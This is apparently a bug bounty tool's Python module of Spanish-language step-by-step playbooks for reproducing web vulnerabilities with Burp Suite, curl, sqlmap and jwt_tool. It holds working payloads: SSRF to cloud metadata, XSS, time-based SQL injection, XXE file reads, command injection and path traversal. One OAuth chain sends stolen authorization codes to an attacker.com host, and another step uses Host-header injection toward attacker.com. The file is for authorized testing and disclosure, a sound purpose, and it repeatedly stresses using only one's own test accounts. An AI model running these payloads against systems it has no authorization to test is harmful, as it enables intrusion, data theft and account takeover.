"""Per-vulnerability reproduction playbooks ("masticado" step-by-step).

Each playbook is a list of atomic steps (title/detail/command/screenshot) that
walk a hunter through recreating a specific vulnerability class with Burp Suite,
exact clicks and exact commands. They serve two purposes:

1. Deterministic guides (no LLM): the matched playbook is injected as the
   exploitation steps, so the guide is detailed even offline.
2. LLM guides: the matched playbook is handed to the model as a concrete
   reference it must expand and adapt to the real finding (never shrink).

Placeholders {asset} (full URL/base) and {host} (hostname) are filled in when a
playbook is instantiated for a concrete finding.
"""
from __future__ import annotations

# Order matters: the first category whose keywords match the finding wins.
CATEGORY_KEYWORDS = [
    ("idor", ("idor", "bola", "insecure direct object", "object reference", "broken object level")),
    ("bfla", ("bfla", "function level", "broken function", "privilege escalation", "escalada de privilegios", "admin endpoint")),
    ("ssrf", ("ssrf", "server side request", "server-side request")),
    ("sqli", ("sqli", "sql injection", "inyección sql", "inyeccion sql")),
    ("xss", ("xss", "cross site scripting", "cross-site scripting")),
    ("open_redirect", ("open redirect", "redirección abierta", "redireccion abierta")),
    ("ssti", ("ssti", "template injection", "plantilla")),
    ("lfi", ("lfi", "path traversal", "directory traversal", "file inclusion", "traversal")),
    ("xxe", ("xxe", "xml external", "entidad externa")),
    ("jwt", ("jwt", "json web token", "bearer", "alg=none", "firma jwt", "claims de rol")),
    ("auth_reset", ("reset de contraseña", "reset password", "olvidé mi contraseña", "forgot password", "host header injection", "x-forwarded-host")),
    ("auth", ("jwt", "token", "session", "sesión", "sesion", "2fa", "mfa", "login", "authentication", "autenticación", "autenticacion", "reset", "oauth")),
    ("csrf", ("csrf", "cross site request forgery", "cross-site request forgery")),
    ("upload", ("file upload", "subida de archivo", "unrestricted upload", "arbitrary file")),
    ("rce", ("rce", "remote code", "command injection", "ejecución de código", "ejecucion de codigo", "inyección de comandos", "inyeccion de comandos")),
    ("cors", ("cors", "cross-origin resource sharing")),
    ("race", ("race condition", "condición de carrera", "condicion de carrera")),
    ("takeover", ("subdomain takeover", "takeover", "cname colgante", "dangling")),
    ("secrets", ("secret", "secreto", "api key", "api_key", "credential", "credencial", "hardcoded", "token filtrado")),
    ("business_logic", ("business logic", "flujo de negocio", "bypass de workflow", "workflow", "paso final", "estado del flujo")),
    ("insecure_deserialization", ("deserialización", "deserializacion", "pickle", "ysoserial", "phpggc", "object serialization", "objeto serializado")),
]


def detect_category(finding: dict) -> str | None:
    blob = f"{finding.get('title') or ''} {finding.get('vuln_type') or ''} {finding.get('description') or ''}".lower()
    for cat, kws in CATEGORY_KEYWORDS:
        if any(k in blob for k in kws):
            return cat
    return None


# --- building blocks ------------------------------------------------------

def _repeater(detail_extra: str = "") -> str:
    return (
        "1) En Burp ve a Proxy > HTTP history y localiza la petición objetivo (usa el filtro por "
        "host/URL de la barra superior si hay mucho ruido).\n"
        "2) Haz clic derecho sobre ella > «Send to Repeater» (o Ctrl+R). Cambia a la pestaña "
        "Repeater (arriba).\n"
        + detail_extra
    )


# --- playbooks ------------------------------------------------------------

PLAYBOOKS: dict[str, list[dict]] = {
    "idor": [
        {
            "title": "Capturar una petición propia que referencia un objeto por ID",
            "detail": (
                "1) Con la sesión de la Cuenta A (atacante) y Burp interceptando, abre un recurso "
                "TUYO (una factura, un perfil, un mensaje, un pedido…).\n"
                "2) En Proxy > HTTP history localiza la petición que trae ese objeto (verás algo "
                "como GET /api/orders/1001 o ?id=1001).\n"
                "3) Anota el patrón del identificador (numérico secuencial, UUID, hash) y el valor "
                "exacto de TU objeto (Cuenta A)."
            ),
            "command": "curl -s -i '{asset}' -H 'Authorization: Bearer <TOKEN_DE_A>' -H 'User-Agent: <tu-usuario>-BugBountyAI' | head -n 40",
            "screenshot": "Captura de Proxy > HTTP history con tu petición seleccionada y, en el panel inferior, la URL con tu ID de objeto (Cuenta A) y la respuesta 200 con tus datos.",
            "expected": "Ves tu propia petición en HTTP history y la respuesta 200 contiene datos tuyos (nombre, email, id de la Cuenta A). Anota el ID exacto que aparece en la URL.",
        },
        {
            "title": "Obtener el ID del objeto de la Cuenta B (víctima)",
            "detail": (
                "1) Cambia al perfil/navegador de la Cuenta B (víctima) e inicia sesión.\n"
                "2) Crea o abre un recurso propio de B equivalente al de A y anota su ID (p. ej. "
                "1002). No uses datos de terceros reales: solo tus dos cuentas de prueba.\n"
                "3) Vuelve al perfil de la Cuenta A sin cerrar la sesión de B."
            ),
            "command": "",
            "screenshot": "Captura del perfil de la Cuenta B mostrando su objeto y el ID (p. ej. 1002), para probar luego que A accede a algo que es de B.",
            "expected": "Tienes dos IDs distintos: el de tu objeto en la Cuenta A y el del objeto equivalente en la Cuenta B.",
        },
        {
            "title": "Reemplazar el ID en Repeater con la sesión de A",
            "detail": _repeater(
                "3) En la petición, sustituye TU ID (de A) por el ID del objeto de la Cuenta B "
                "(deja intactas tus cookies/Authorization de la Cuenta A).\n"
                "4) Pulsa «Send» (Ctrl+Enter) y observa el panel Response: Status code, Length y "
                "el cuerpo.\n"
                "5) Si devuelve 200 con los datos de la Cuenta B, es un IDOR confirmado: estás "
                "leyendo datos de otra cuenta usando TU sesión."
            ),
            "command": "curl -s -i '{asset_b}' -H 'Authorization: Bearer <TOKEN_DE_A>' -H 'User-Agent: <tu-usuario>-BugBountyAI' | head -n 40",
            "screenshot": "Captura de Repeater con la petición enviada por la Cuenta A pidiendo el ID de la Cuenta B, mostrando Status 200 y en la respuesta datos que pertenecen a B (tu marca de prueba). Resalta el ID y el dato que confirma el acceso cruzado.",
            "expected": "Con la sesión de A, la respuesta es 200 y el cuerpo contiene datos de la Cuenta B (nombre/email/ID que no son tuyos). Eso confirma el IDOR. Si devuelve 403/404 o datos de A, no es IDOR (o hay otro control).",
        },
        {
            "title": "Comprobar escritura y IDs vecinos (ampliar impacto)",
            "detail": (
                "1) Si la lectura funciona, prueba también métodos de escritura sobre el objeto de "
                "B: cambia el método a PUT/PATCH/DELETE en Repeater (clic en el verbo) y envía un "
                "cambio inocuo.\n"
                "2) Para demostrar alcance, selecciona el ID y envíalo a Intruder (Ctrl+I): ataque "
                "Sniper, payload de números (p. ej. 1000–1010), Start attack y ordena por Length/"
                "Status para ver cuántos objetos ajenos respondes.\n"
                "3) NO extraigas datos masivos de usuarios reales: con 1–2 IDs propios basta para "
                "demostrarlo; parar ahí es parte del alcance responsable."
            ),
            "command": "curl -s -i -X PUT '{asset_b}' -H 'Authorization: Bearer <TOKEN_DE_A>' -H 'Content-Type: application/json' -H 'User-Agent: <tu-usuario>-BugBountyAI' -d '{\"note\":\"poc-idor\"}' | head -n 40",
            "screenshot": "Captura de Repeater (o del resultado de Intruder) mostrando que A puede modificar o enumerar objetos de B. Incluye el verbo HTTP y el Status.",
            "expected": "PUT/DELETE sobre el objeto de B devuelve 200/204 y acepta el cambio, o Intruder lista varios IDs ajenos con 200. Eso eleva el impacto (escritura, no solo lectura).",
        },
    ],
    "ssrf": [
        {
            "title": "Preparar un punto de escucha fuera de banda (OOB)",
            "detail": (
                "1) Abre Burp > pestaña Collaborator (Pro) y pulsa «Copy to clipboard» para copiar "
                "un subdominio único (algo.oastify.com). Sin Pro, usa interactsh-client "
                "(proyecto ProjectDiscovery) o un webhook/servidor propio que controles.\n"
                "2) Ese dominio será tu «canario»: si el servidor del objetivo lo visita, tendrás "
                "prueba de SSRF."
            ),
            "command": "interactsh-client",
            "screenshot": "Captura de Burp Collaborator (o de interactsh-client en la terminal) con el subdominio único que vas a usar como canario.",
            "expected": "Tienes un subdominio único solo tuyo (p. ej. a1b2c3d4.oastify.com) listo para inyectar.",
        },
        {
            "title": "Inyectar tu canario en el parámetro que acepta una URL",
            "detail": _repeater(
                "3) Localiza el parámetro que recibe una URL (avatar por URL, webhook, import, "
                "render de PDF, «fetch», preview de enlaces…).\n"
                "4) Sustituye su valor por tu dominio Collaborator/interactsh (p. ej. "
                "http://<TU-ID>.oastify.com) y pulsa Send.\n"
                "5) Revisa Collaborator > «Poll now» (o la consola de interactsh): si aparece una "
                "interacción DNS/HTTP desde la IP del objetivo, el servidor hizo la petición por ti."
            ),
            "command": "curl -s -i -X POST '{asset}' -H 'Content-Type: application/json' -H 'User-Agent: <tu-usuario>-BugBountyAI' -d '{\"url\":\"http://<TU-ID>.oastify.com\"}' | head -n 40",
            "screenshot": "Captura de Burp Collaborator con la interacción DNS/HTTP recibida (fecha, tipo e IP de origen) junto a la petición que la provocó en Repeater.",
            "expected": "En Collaborator / interactsh aparece una interacción (DNS o HTTP) cuya IP de origen es del objetivo. Eso confirma SSRF: el servidor del programa llamó a tu dominio.",
        },
        {
            "title": "Intentar escalar a metadata de la nube / servicios internos",
            "detail": (
                "1) Solo si el programa lo permite y sin extraer secretos reales más allá de la "
                "prueba mínima: apunta el parámetro a direcciones internas típicas.\n"
                "2) AWS: http://169.254.169.254/latest/meta-data/ ; GCP/Azure con su cabecera "
                "correspondiente. Prueba también http://127.0.0.1:<puerto> y http://localhost.\n"
                "3) Si la respuesta refleja contenido interno (o cambia Status/Length frente a un "
                "dominio externo), documenta la diferencia SIN volcar credenciales completas."
            ),
            "command": "curl -s -i -X POST '{asset}' -H 'Content-Type: application/json' -H 'User-Agent: <tu-usuario>-BugBountyAI' -d '{\"url\":\"http://169.254.169.254/latest/meta-data/\"}' | head -n 40",
            "screenshot": "Captura de Repeater mostrando la respuesta del objetivo al apuntar a un recurso interno (metadata/localhost), con la diferencia de Status/Length respecto a un dominio externo. Oculta cualquier credencial.",
            "expected": "La respuesta contiene metadatos internos (id de instancia, IPs privadas, roles) o un Status/Length distinto al de un dominio externo. Si ves credenciales, detente: solo anota que son accesibles, no las extraigas.",
        },
    ],
    "xss": [
        {
            "title": "Localizar el punto de inyección reflejado/almacenado",
            "detail": (
                "1) Con Burp activo, navega hasta el campo o parámetro sospechoso e introduce una "
                "marca única inofensiva, p. ej. bbaixss123.\n"
                "2) En Proxy > HTTP history busca esa marca en la respuesta (clic en la petición > "
                "pestaña Response > Ctrl+F > bbaixss123) y fíjate en el CONTEXTO donde aparece: "
                "¿dentro de HTML, de un atributo, de <script>, de un href?"
            ),
            "command": "curl -s '{asset}' | grep -n 'bbaixss123'",
            "screenshot": "Captura de la respuesta en Burp con tu marca única reflejada, resaltando el contexto (HTML/atributo/script) donde aparece.",
            "expected": "Tu marca única (bbaixss123) aparece en la respuesta del servidor. Anota el contexto: ¿está dentro de una etiqueta HTML, de un atributo o dentro de <script>?",
        },
        {
            "title": "Construir el payload según el contexto y enviarlo por Repeater",
            "detail": _repeater(
                "3) Elige el payload según el contexto: en HTML <script>alert(document.domain)"
                "</script>; en atributo \"><img src=x onerror=alert(document.domain)>; en JS "
                "';alert(document.domain);//.\n"
                "4) Coloca el payload en el parámetro, pulsa Send y comprueba en Response que sale "
                "sin escapar (sin convertir < en &lt;)."
            ),
            "command": "curl -s -G '{asset}' --data-urlencode 'q=<img src=x onerror=alert(document.domain)>' -H 'User-Agent: <tu-usuario>-BugBountyAI' -i | head -n 40",
            "screenshot": "Captura de Repeater con el payload en la petición y, en la respuesta, el payload devuelto SIN escapar (los < siguen siendo <).",
            "expected": "El payload que enviaste aparece en la respuesta SIN escapar (los < y > siguen tal cual). Si se escapan (&lt; &gt;), no hay XSS en ese contexto.",
        },
        {
            "title": "Probar la ejecución real en el navegador",
            "detail": (
                "1) Copia la URL final (con el payload) o reproduce el envío del formulario en el "
                "navegador con el proxy activo.\n"
                "2) Debe aparecer el alert con el dominio del objetivo (document.domain), lo que "
                "prueba ejecución en su origen. Para XSS almacenado, recarga la página como otro "
                "usuario de prueba y confirma que también salta ahí.\n"
                "3) Usa alert(document.domain) (no payloads dañinos ni robo de cookies reales); "
                "con demostrar la ejecución basta."
            ),
            "command": "",
            "screenshot": "Captura del navegador con el alert(document.domain) visible y la barra de direcciones mostrando el dominio del objetivo y la URL con el payload.",
            "expected": "Aparece un cuadro de alert con el dominio del objetivo (p. ej. «ejemplo.com»). Eso confirma ejecución de JavaScript en el origen vulnerable = XSS.",
        },
    ],
    "sqli": [
        {
            "title": "Detectar la inyección con una prueba lógica (sin volcar datos)",
            "detail": _repeater(
                "3) En el parámetro sospechoso envía primero una comilla ' y observa si cambia el "
                "Status/Length o aparece un error SQL.\n"
                "4) Confirma con un par booleano: valor AND 1=1 (verdadero) frente a valor AND 1=2 "
                "(falso). Si las respuestas difieren de forma consistente, hay SQLi.\n"
                "5) Para inyección ciega por tiempo, prueba una carga que duerma el servidor y "
                "compara el tiempo de respuesta (columna Time en Repeater)."
            ),
            "command": "curl -s -G '{asset}' --data-urlencode \"id=1' AND SLEEP(5)-- -\" -H 'User-Agent: <tu-usuario>-BugBountyAI' -w '\\nTiempo: %{time_total}s\\n' | head -n 40",
            "screenshot": "Captura de Repeater mostrando la diferencia entre 1=1 y 1=2 (o el retardo de la inyección por tiempo), con Status/Length/Time visibles.",
            "expected": "Las respuestas de AND 1=1 y AND 1=2 difieren (distinto Status/Length/cuerpo), o la inyección por tiempo retarda ~5 segundos. Eso confirma SQLi sin volcar datos reales.",
        },
        {
            "title": "Confirmar de forma controlada con sqlmap",
            "detail": (
                "1) Guarda la petición vulnerable desde Burp: clic derecho > «Copy to file» o "
                "«Save item» para obtener un fichero request.txt.\n"
                "2) Lanza sqlmap sobre ese request marcando el parámetro, con nivel bajo para no "
                "saturar. Limítate a demostrar (banner, usuario, BD actual); NO vuelques tablas de "
                "usuarios reales.\n"
                "3) Guarda la salida que confirme el DBMS y la inyección como evidencia."
            ),
            "command": "sqlmap -r request.txt -p id --batch --banner --current-user --current-db --level 1 --risk 1",
            "screenshot": "Captura de la terminal con sqlmap confirmando el parámetro inyectable y el DBMS/usuario/BD actual (sin datos de clientes reales).",
            "expected": "sqlmap confirma que el parámetro es inyectable y muestra el DBMS (MySQL, PostgreSQL…), el usuario de la BD y la BD actual. Eso es suficiente como prueba de impacto.",
        },
        {
            "title": "Extraer información de forma controlada (versión, usuario, BD)",
            "detail": (
                "1) Usa sqlmap con opciones de bajo nivel para extraer solo metadatos no sensibles del servidor.\n"
                "2) Comandos seguros: --current-user, --current-db, --banner, --hostname. NO uses --dump, --tables, --passwords ni nada que exponga datos de usuarios reales.\n"
                "3) Guarda la salida como evidencia del impacto: qué DBMS corre, bajo qué usuario y qué BD actual.\n"
                "4) Detente aquí: demostrar la inyección y el DBMS es suficiente para el reporte."
            ),
            "command": "sqlmap -r request.txt -p id --batch --banner --current-user --current-db --hostname --level 1 --risk 1",
            "screenshot": "Captura de la terminal con sqlmap mostrando el DBMS, el usuario de la BD, la BD actual y el hostname (sin datos de tablas de usuarios reales).",
            "expected": "sqlmap muestra el banner del DBMS, el usuario de conexión, la BD actual y el hostname del servidor. Eso confirma el entorno vulnerable sin exponer datos de terceros.",
        },
    ],
    "open_redirect": [
        {
            "title": "Identificar el parámetro de redirección",
            "detail": _repeater(
                "3) Busca parámetros tipo next, url, redirect, returnTo, dest, continue, callback.\n"
                "4) Cambia su valor por tu dominio (https://example.net) y envía la petición.\n"
                "5) Mira la respuesta: un 30x con Location: https://example.net (o un meta/JS "
                "redirect hacia ahí) confirma el open redirect."
            ),
            "command": "curl -sk -i '{asset}' | grep -i '^location:'",
            "screenshot": "Captura de Repeater con el parámetro apuntando a tu dominio y la cabecera Location de la respuesta redirigiendo fuera del sitio.",
            "expected": "La respuesta devuelve un 30x con la cabecera Location: https://example.net (tu dominio), o el navegador te lleva fuera del sitio. Eso confirma open redirect.",
        },
        {
            "title": "Probar bypasses y valorar el encadenado",
            "detail": (
                "1) Si filtran dominios, prueba variantes: //example.net, https:example.net, "
                "https://objetivo.com@example.net, /\\example.net, o un subdominio que controles.\n"
                "2) Un open redirect suele ser low por sí solo; su valor sube si lo encadenas con "
                "OAuth (robo de code en redirect_uri) o con un SSRF. Documenta el encadenado si "
                "aplica para justificar mayor severidad."
            ),
            "command": "",
            "screenshot": "Captura del navegador siguiendo la redirección hasta tu dominio externo, con la URL de origen (del objetivo) y el destino visibles.",
            "expected": "El navegador te redirige fuera del sitio objetivo a tu dominio controlado. Eso confirma que el open redirect es explotable.",
        },
        {
            "title": "Encadenar con OAuth (robo de código de autorización)",
            "detail": (
                "1) Localiza el flujo de OAuth/OpenID Connect del programa (login con Google, GitHub, etc.).\n"
                "2) Busca el parámetro redirect_uri en la petición de autorización.\n"
                "3) Cambia su valor por tu open redirect (p. ej. https://tu-dominio.com/redirect?next=https://attacker.com/steal?code=CODE).\n"
                "4) Completa el flujo de login: el servidor redirige a tu open redirect con el código de autorización en la URL.\n"
                "5) Captura el código desde tu servidor y úsalo para intercambiarlo por un token de acceso (account takeover).\n"
                "6) Solo con tus propias cuentas de prueba; nunca captures códigos de usuarios reales."
            ),
            "command": "",
            "screenshot": "Captura de tu servidor/registros mostrando el código de autorización (code) recibido tras el flujo OAuth encadenado con el open redirect. Tapa cualquier dato de usuario real.",
            "expected": "Recibes en tu servidor el parámetro `code` de OAuth tras la redirección encadenada. Eso demuestra account takeover vía OAuth + open redirect (severidad alta/crítica).",
        },
    ],
    "ssti": [
        {
            "title": "Detectar la plantilla con una operación matemática",
            "detail": _repeater(
                "3) En el campo reflejado envía {{7*7}} y ${7*7} y #{7*7}.\n"
                "4) Si en la respuesta aparece 49, el valor se evalúa en el servidor: hay SSTI. El "
                "payload que funcione indica el motor (Jinja2, Twig, Freemarker, Velocity…)."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'name={{7*7}}'",
            "screenshot": "Captura de Repeater con {{7*7}} en la petición y 49 en la respuesta, probando la evaluación en servidor.",
            "expected": "La respuesta muestra 49 (u otro resultado de la operación matemática), lo que significa que el servidor evaluó tu plantilla: hay SSTI.",
        },
        {
            "title": "Demostrar impacto de forma mínima",
            "detail": (
                "1) Según el motor, usa un payload de PoC que liste la config o el usuario actual, "
                "sin ejecutar comandos destructivos (p. ej. en Jinja2 leer una variable de "
                "configuración).\n"
                "2) Si demuestras lectura de datos del servidor o RCE, documenta solo lo mínimo "
                "(id del usuario del proceso) y detente; no toques el sistema de ficheros real."
            ),
            "command": "",
            "screenshot": "Captura de Repeater con el PoC del motor de plantillas devolviendo información del servidor (p. ej. el usuario del proceso), suficiente para demostrar el impacto.",
        },
    ],
    "lfi": [
        {
            "title": "Probar secuencias de traversal en el parámetro de fichero",
            "detail": _repeater(
                "3) En el parámetro que referencia un fichero (file, path, doc, template, page) "
                "envía ../../../../etc/passwd y, en Windows, ..\\..\\..\\windows\\win.ini.\n"
                "4) Si la respuesta muestra el contenido del fichero (root:x:0:0 en Linux), es LFI/"
                "path traversal.\n"
                "5) Si filtran ../, prueba codificaciones: %2e%2e%2f, doble URL-encode %252e%252e"
                "%252f, o ....// (bypass por filtrado simple)."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'file=../../../../etc/passwd'",
            "screenshot": "Captura de Repeater con la secuencia de traversal en la petición y el contenido de /etc/passwd (o win.ini) en la respuesta.",
            "expected": "La respuesta muestra el contenido de /etc/passwd (p. ej. «root:x:0:0») o de win.ini. Eso confirma que se lee un fichero arbitrario del servidor = LFI / path traversal.",
        },
    ],
    "xxe": [
        {
            "title": "Enviar un XML con una entidad externa",
            "detail": _repeater(
                "3) Cambia el Content-Type a application/xml (o localiza un endpoint que ya reciba "
                "XML, SOAP o SAML).\n"
                "4) Envía un cuerpo con una entidad que lea un fichero local; comprueba si su "
                "contenido se refleja en la respuesta. Para XXE ciego, apunta la entidad a tu "
                "Collaborator/interactsh y revisa la interacción OOB."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Content-Type: application/xml' --data '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><r>&x;</r>'",
            "screenshot": "Captura de Repeater con el payload XXE en la petición y, en la respuesta, el contenido del fichero local (o la interacción OOB en Collaborator para el caso ciego).",
            "expected": "La respuesta muestra el contenido del fichero local (p. ej. el hostname del servidor) o recibes la interacción OOB en Collaborator. Eso confirma XXE.",
        },
    ],
    "auth": [
        {
            "title": "Capturar y decodificar el token/sesión",
            "detail": (
                "1) Inicia sesión con la Cuenta A y, en Proxy > HTTP history, localiza la cabecera "
                "Authorization o la cookie de sesión.\n"
                "2) Si es un JWT (tres bloques separados por puntos), pégalo en Burp Decoder o en "
                "jwt.io para ver header y payload: fíjate en alg, exp y los claims de rol/usuario."
            ),
            "command": "jwt_tool <TOKEN>",
            "screenshot": "Captura del JWT decodificado mostrando alg, exp y los claims (rol, id de usuario). Tapa el token completo.",
            "expected": "Ves el header y payload del JWT descodificados: el algoritmo (alg), la expiración (exp) y los claims de rol/usuario. Eso te dice qué vectores probar a continuación.",
        },
        {
            "title": "Probar la manipulación (alg=none, firma, caducidad, rol)",
            "detail": _repeater(
                "3) Prueba vectores según el caso: alg=none y firma vacía; cambiar un claim de rol "
                "(user→admin) y reenviar; reutilizar un token tras el logout; aceptar un token "
                "caducado.\n"
                "4) Envía cada variante a un endpoint protegido y compara Status/contenido: si una "
                "variante manipulada sigue autenticada o escala privilegios, es reportable."
            ),
            "command": "jwt_tool <TOKEN> -X a -I -pc role -pv admin",
            "screenshot": "Captura de Repeater enviando el token manipulado a un endpoint protegido y recibiendo 200 con privilegios o datos que no deberías tener.",
            "expected": "El servidor acepta el token manipulado (200) y te devuelve datos o privilegios de administrador, o un token caducado sigue funcionando. Eso confirma el fallo de autenticación/autorización.",
        },
        {
            "title": "Verificar el fallo con dos cuentas / sesión limpia",
            "detail": (
                "1) Confirma el impacto repitiendo desde una sesión limpia (otro perfil) para "
                "descartar un estado previo.\n"
                "2) Si es account takeover vía reset/OAuth, documenta la cadena completa (petición "
                "de reset con Host/X-Forwarded-Host hacia tu dominio, token recibido, uso del "
                "token) usando solo tus cuentas de prueba A y B."
            ),
            "command": "",
            "screenshot": "Captura que demuestra el acceso no autorizado reproducido desde una sesión limpia (perfil distinto), con la marca de tus cuentas de prueba.",
        },
    ],
    "auth_reset": [
        {
            "title": "Localizar el endpoint de reset de contraseña",
            "detail": (
                "1) Encuentra la función «¿Olvidaste tu contraseña?» / «Reset de contraseña» en la app.\n"
                "2) Con Burp interceptando, solicita un reset con tu propia cuenta de prueba (Cuenta A).\n"
                "3) En Proxy > HTTP history localiza la petición POST al endpoint de reset (p. ej. /api/auth/reset-password).\n"
                "4) Anota el cuerpo de la petición y las cabeceras (Content-Type, host, etc.)."
            ),
            "command": "curl -s -i -X POST '{asset}' -H 'Content-Type: application/json' -H 'User-Agent: <tu-usuario>-BugBountyAI' -d '{\"email\":\"cuentaA@test.com\"}' | head -n 40",
            "screenshot": "Captura de HTTP history con la petición de reset de contraseña y su respuesta (200/202/302).",
            "expected": "Localizas el endpoint de reset y su formato de petición. La respuesta confirma que el servidor aceptó la solicitud de reset para tu email.",
        },
        {
            "title": "Probar Host header injection en el reset",
            "detail": (
                "1) Envía la petición de reset a Repeater.\n"
                "2) Añade o modifica la cabecera Host (o X-Forwarded-Host) apuntando a tu dominio controlado (p. ej. attacker.com).\n"
                "3) Reenvía la petición y observa si el enlace de reset en la respuesta (o en el email que recibes) apunta a tu dominio.\n"
                "4) Si el servidor genera el enlace de reset usando tu Host, un atacante podría robar el token de reset al hacer clic la víctima.\n"
                "5) Solo con tu propia cuenta de prueba; nunca captures tokens de usuarios reales."
            ),
            "command": "curl -s -i -X POST '{asset}' -H 'Content-Type: application/json' -H 'Host: attacker.com' -H 'X-Forwarded-Host: attacker.com' -H 'User-Agent: <tu-usuario>-BugBountyAI' -d '{\"email\":\"cuentaA@test.com\"}' | head -n 40",
            "screenshot": "Captura de Repeater con la cabecera Host: attacker.com y la respuesta donde el enlace de reset (o Location) apunta a attacker.com.",
            "expected": "La respuesta incluye un enlace de reset que apunta a tu dominio controlado (attacker.com) en lugar del dominio original. Eso confirma Host header injection en el reset de contraseña (account takeover).",
        },
        {
            "title": "Documentar la cadena completa (solo con cuentas propias)",
            "detail": (
                "1) Si confirmas el inyección, documenta la cadena completa: petición de reset con Host manipulado → enlace de reset recibido → uso del token (solo con tu cuenta B de prueba).\n"
                "2) No completes el reset de una cuenta real; solo demuestra que el token llegaría a tu servidor.\n"
                "3) Captura el email o la respuesta con el token de reset (tapa datos de terceros)."
            ),
            "command": "",
            "screenshot": "Captura del email o respuesta mostrando el enlace de reset con tu dominio (tapa el token real y datos de terceros).",
            "expected": "Tienes documentada la cadena completa: el servidor genera un enlace de reset hacia tu dominio con un token válido para tu cuenta de prueba. Eso confirma el impacto de account takeover.",
        },
    ],
    "csrf": [
        {
            "title": "Confirmar que la acción no exige token anti-CSRF válido",
            "detail": _repeater(
                "3) Localiza una acción sensible que cambie estado (cambiar email, transferir, "
                "borrar).\n"
                "4) En Repeater, elimina la cabecera/parámetro CSRF-token (o ponle un valor "
                "inválido) manteniendo la cookie de sesión, y reenvía. Si la acción se ejecuta "
                "(200 y el cambio se aplica), no hay protección CSRF efectiva.\n"
                "5) Comprueba también si acepta la petición sin cabeceras tipo Origin/Referer."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Cookie: session=<COOKIE_DE_A>' -d 'email=atacante@test.com'",
            "screenshot": "Captura de Repeater con la petición sin token CSRF (o inválido) devolviendo 200 y aplicando el cambio con solo la cookie de sesión.",
            "expected": "Sin el token anti-CSRF (o con uno inválido), la petición devuelve 200 y se aplica el cambio (email cambiado, borrado, transferencia…). Eso confirma que no hay protección CSRF efectiva.",
        },
        {
            "title": "Generar y probar el PoC HTML",
            "detail": (
                "1) En Burp (Pro) usa clic derecho > Engagement tools > Generate CSRF PoC; sin Pro, "
                "escribe un <form> HTML que envíe la misma petición con autosubmit.\n"
                "2) Abre el PoC en el navegador con la sesión de la víctima (Cuenta B) activa y "
                "comprueba que la acción se ejecuta sin su consentimiento.\n"
                "3) Guarda el HTML del PoC: tendrás que adjuntarlo al reporte."
            ),
            "command": "",
            "screenshot": "Captura del PoC HTML ejecutándose en el navegador de la Cuenta B y el resultado (el cambio aplicado en la cuenta de B).",
            "expected": "Al abrir el PoC con la sesión de la Cuenta B, la acción se ejecuta sola (cambio de email, borrado…) sin que B lo consienta. Eso es la prueba de CSRF.",
        },
    ],
    "upload": [
        {
            "title": "Subir un fichero de prueba y observar cómo se guarda",
            "detail": (
                "1) Con Burp activo, sube una imagen legítima y localiza la petición POST de subida "
                "en HTTP history.\n"
                "2) Anota la URL donde queda accesible el fichero y el nombre/ruta resultante "
                "(¿respeta tu nombre?, ¿es pública?, ¿secuencial?)."
            ),
            "command": "",
            "screenshot": "Captura de la petición de subida en Burp y de la URL pública donde queda el fichero.",
        },
        {
            "title": "Intentar el bypass con un PoC inocuo en Repeater",
            "detail": _repeater(
                "3) Envía la subida a Repeater y manipula el nombre/Content-Type: doble extensión "
                "(poc.php.jpg), extensiones alternativas (.phtml, .phar), Content-Type image/jpeg "
                "con cuerpo de script, o SVG con onload.\n"
                "4) Usa SIEMPRE un PoC inofensivo (p. ej. <?php echo 123; ?> o un SVG con "
                "alert(document.domain)); nunca una webshell real.\n"
                "5) Accede a la URL resultante: si el servidor ejecuta/renderiza tu contenido, hay "
                "subida insegura."
            ),
            "command": "curl -sk -X POST '{asset}' -F 'file=@poc.php.jpg;type=image/jpeg'",
            "screenshot": "Captura de Repeater con el fichero manipulado aceptado y del navegador/terminal accediendo a la URL donde el PoC inocuo se ejecuta o renderiza.",
            "expected": "El servidor acepta el fichero con extensión/script no permitido y, al acceder a su URL, se ejecuta o renderiza tu contenido inocuo (p. ej. muestra 123 o salta un alert). Eso confirma subida insegura.",
        },
    ],
    "rce": [
        {
            "title": "Inyectar un separador de comandos controlado",
            "detail": _repeater(
                "3) En el parámetro sospechoso añade separadores con un comando inofensivo y de "
                "efecto medible: ; id, | id, `id`, $(id), o un ping a tu Collaborator.\n"
                "4) Si la respuesta incluye la salida de id (uid=…) o recibes la interacción OOB, "
                "hay inyección de comandos. Para ciega, usa el retardo (sleep) o el canario OOB."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'host=127.0.0.1; id'",
            "screenshot": "Captura de Repeater con la salida de `id` (uid=/gid=) en la respuesta, o la interacción recibida en Collaborator para el caso ciego.",
            "expected": "La respuesta incluye la salida de `id` (uid=…/gid=…) o recibes la interacción OOB en Collaborator. Eso confirma que ejecutaste comandos en el servidor = RCE / inyección de comandos.",
        },
        {
            "title": "Demostrar el alcance sin dañar el sistema",
            "detail": (
                "1) Con demostrar la ejecución (id, hostname, whoami) es suficiente para el "
                "reporte; no descargues herramientas, no abras reverse shells persistentes ni "
                "toques ficheros del sistema.\n"
                "2) Documenta el comando, su salida y la marca de tiempo."
            ),
            "command": "",
            "screenshot": "Captura con la salida de un segundo comando inocuo (p. ej. hostname) confirmando ejecución estable, con marca de tiempo.",
        },
    ],
    "cors": [
        {
            "title": "Comprobar el reflejo del Origin con credenciales",
            "detail": _repeater(
                "3) Añade a la petición una cabecera Origin: https://evil.example y reenvía.\n"
                "4) En la respuesta mira Access-Control-Allow-Origin y Access-Control-Allow-"
                "Credentials. Si refleja tu Origin arbitrario Y Allow-Credentials es true, "
                "cualquier web puede leer datos autenticados de la víctima.\n"
                "5) Prueba también Origin: null y subdominios de confianza."
            ),
            "command": "curl -sk -i '{asset}' -H 'Origin: https://evil.example' | grep -i '^access-control'",
            "screenshot": "Captura de Repeater con Origin: https://evil.example en la petición y, en la respuesta, Access-Control-Allow-Origin reflejándolo junto a Allow-Credentials: true.",
            "expected": "La respuesta devuelve Access-Control-Allow-Origin: https://evil.example (reflejo de tu origen arbitrario) y Access-Control-Allow-Credentials: true. Eso confirma CORS mal configurado: cualquier web puede leer datos autenticados.",
        },
        {
            "title": "PoC de robo de datos desde un origen externo",
            "detail": (
                "1) Monta una página sencilla que haga fetch('{asset}', {credentials:'include'}) y "
                "muestre la respuesta.\n"
